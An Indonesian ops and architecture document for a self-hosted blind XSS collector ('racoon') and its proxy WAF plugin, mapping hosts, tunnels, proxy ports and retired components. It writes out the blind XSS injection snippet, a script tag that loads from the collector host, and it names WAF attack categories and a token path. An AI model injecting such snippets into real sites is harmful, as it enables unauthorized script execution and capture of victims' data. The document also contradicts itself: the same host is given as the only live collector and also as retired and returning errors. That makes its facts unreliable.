# Arsitektur racoon vs racoonwanWAF (kanonis, 14 Des 2026)

Dokumen ini adalah satu-satunya pegangan soal "ini apa dan lewat pintu
mana". Kalau ada penjelasan lain yang bertentangan dengan dokumen ini,
dokumen ini yang menang.

## Dua peran yang berbeda (jangan tertukar)

- **racoon — aplikasi blind XSS self-host.** Satu aplikasi PHP di folder
  ini, dilayani Apache origin di `127.0.0.1:8099`. Dashboard blind XSS
  adalah `index.php` aplikasi ini — isinya sama di host mana pun pintu
  masuknya. Snippet `<script src="//host/p.php?...">` dan beacon-nya
  adalah produk aplikasi ini.
- **racoonwanWAF — lapisan proteksi proxy.** Bukan aplikasi PHP.
  Ia adalah plugin inspeksi (`racoonwan-waf`) di instance khusus
  `skyProxy_WAF` (:18082) yang memeriksa request yang lewat untuk
  sampai ke origin. Konsol adminnya adalah `waf.php`, dilayani origin
  yang sama tetapi hanya resmi dibuka lewat host `waf.domainkamu.com`.

Satu origin, banyak pintu. Perbedaan antar-host di bawah ini murni
jalur proxy/tunnel di depannya — bukan aplikasi yang berbeda.

## Peta pintu masuk

| Host | Jalur | Isi yang dilayani | Untuk apa |
|---|---|---|---|
| `127.0.0.1:8099` | Langsung ke Apache origin | Aplikasi racoon penuh | Lab lokal, tanpa proxy |
| `racoon.domainkamu.com` | Tunnel racoon: `/` , `/p.php`, `/beacon.php`, dan `/assets/vendor/html2canvas.min.js` → racoon_skyProxy :18081; sisanya 404 di edge. Dashboard hanya localhost `127.0.0.1:8099`. | Collector publik di root; dashboard tidak dipublikasikan | Snippet publik; dashboard/login hanya lokal |
| `waf.domainkamu.com` | Tunnel racoon → racoonwanWAF :18082 → origin (`waf.php`) | Konsol racoonwanWAF saja | Dashboard proteksi: keputusan, host dilindungi, kebijakan, skyProxy, layanan. Di origin ada pagar host: `/` dan `/index.php` di host ini redirect ke `/waf.php`, halaman blind (`.php` lain) redirect ke host racoon, dan `/waf.php` di host racoon redirect balik ke sini. Landing `index.php` hanya milik dashboard blind di host racoon. **Sejak 15 Des 2026 tunnel publik dikunci:** dari internet hanya root collector, `/p.php`, `/beacon.php`, dan html2canvas yang terlayani; semua path dashboard di host racoon dan seluruh host waf membalas 404 di edge. Dashboard dan konsol hanya hidup di localhost (`127.0.0.1:8099`). Cloudflare Access belum diaktifkan di akun ini (`access.api.error.not_enabled`); bila nanti Zero Trust diaktifkan sekali dari dashboard, Access bisa dipasang di depan dashboard tanpa membuka tunnel lagi. |
| `xss.domainkamu.com` | Tunnel sistem → Apache :80 | Aplikasi sistem asli | Ekosistem terpisah — jangan disentuh |

**Status live:** lockdown di atas adalah target/intended (15 Des 2026), bukan jaminan live. Verifikasi terakhir pada zona live yang diamati (spa1.my.id) menunjukkan tunnel masih broad/path-less dan host waf terbuka; jangan anggap 404 sebelum dicek. Terapkan path rules di dashboard/ops, lalu uji ulang.

**Secret WS:** `RACOON_PR_WS_SECRET` disimpan di `localStorage` dan queue (0700) untuk auto-reconnect. Ini trade-off, bukan perlindungan anti-XSS: XSS di origin bisa membacanya dan mengusir sesi lain, dan satu kebocoran merusak semua client di proxy itu. Bila butuh isolasi, pakai secret per client/nonce; jangan taruh secret publik di collector.

## Tiga instance skyProxy (satu codebase, beda peran)

| Port | Instance | Peran |
|---|---|---|
| :18080 | skyProxy lab (`racoon-dashboard`) | Route internal `.lab.local`, cache, dan flows sqlite yang dibaca halaman telemetry lama. |
| :18081 | racoon_skyProxy (`racoon_skyProxy.service`) | Callback saja: `p.php` + `beacon.php`, tanpa inspeksi WAF. |
| :18082 | racoonwanWAF (`racoon-waf`, launcher `skyProxy_WAF.py`) | Jalur dashboard: inspeksi plugin (SQLi/XSS/traversal/scanner/rate-limit), bypass total untuk path callback. Log keputusan di sqlite milik plugin. |

## Halaman di dalam aplikasi racoon

- `index.php` dst — dashboard blind XSS (reports, payloads, sessions).
- `waf.php` — konsol racoonwanWAF. Secara fisik dilayani aplikasi yang
  sama, secara peran milik WAF; pintu resminya hanya host `waf.…`.
- `racoonwan.php` — halaman telemetry lama di dalam aplikasi (flows
  lab + probe Cloudflare + ringkasan keputusan). Bukan konsol WAF;
  konsol WAF adalah `waf.php` di host `waf.…`. Menu header
  "racoonWAF" di aplikasi racoon membuka konsol itu di tab baru.

## Jalur legacy yang sudah dipensiunkan (14 Des 2026)

- Host `racoon.domainkamu.com` dan `public.domainkamu.com` **tidak lagi
  melayani apa pun**: route-nya dihapus dari ketiga config skyProxy,
  tunnel clone dimatikan (`cloudflared-clone` berhenti + unitnya
  dihapus; config tunnelnya diarsip di
  `racoon-data/quarantine/legacy-tunnel-clone-20261214/`). Snippet
  resmi hanya satu: `//racoon.domainkamu.com/p.php?slug=racoon`.
  Objek tunnel clonenya sudah dihapus dari Cloudflare (14 Des 2026,
  tersisa hanya tunnel `racoon` dan `racoon-tunnel`), jadi kedua host
  kini membalas 530. Record DNS di zone masih ada menunjuk tunnel
  mati — penghapusannya tinggal satu perintah
  (`bin/remove-legacy-dns.py --apply`) begitu token Zone:DNS:Edit
  ditulis lokal ke `~/.config/cloudflare/racoon-api.env`; token wrangler
  yang ada scope-nya Workers saja (403 untuk zone, terverifikasi).
- Symlink alias nama lama (`racoon`, `racoon-data`,
  `~/.config/racoon`, state `racoon*`, config publik lama)
  sudah dicabut; semua kode menunjuk nama/path racoon asli. Instance
  publik :18081 kini bernama **racoon_skyProxy** (launcher
  `skyProxy_racoon.py`, config `skyProxy_racoon.json`, unit
  `racoon_skyProxy.service`, header `X-Proxy: racoon_skyProxy`) —
  plugin inspeksinya memang OFF karena lane callback blind tidak
  boleh diinspeksi/diblokir; yang OFF hanya mesin plugin, bukan
  fungsi reverse proxy-nya.

## Yang sudah pensiun

- **SafeLine** (folder `racoonwan/` sudah diarsip ke quarantine lalu dicabut dari proyek 14 Des 2026; 7 image Docker-nya + image Putter sudah dipurge, ±4,3 GB): mati
  sejak 14 Des 2026, digantikan plugin racoonwanWAF di atas.
  Data container tetap di disk untuk rollback (compose up + kembalikan
  tunnel ke :8443). Foldernya kandidat arsip (roadmap E7).
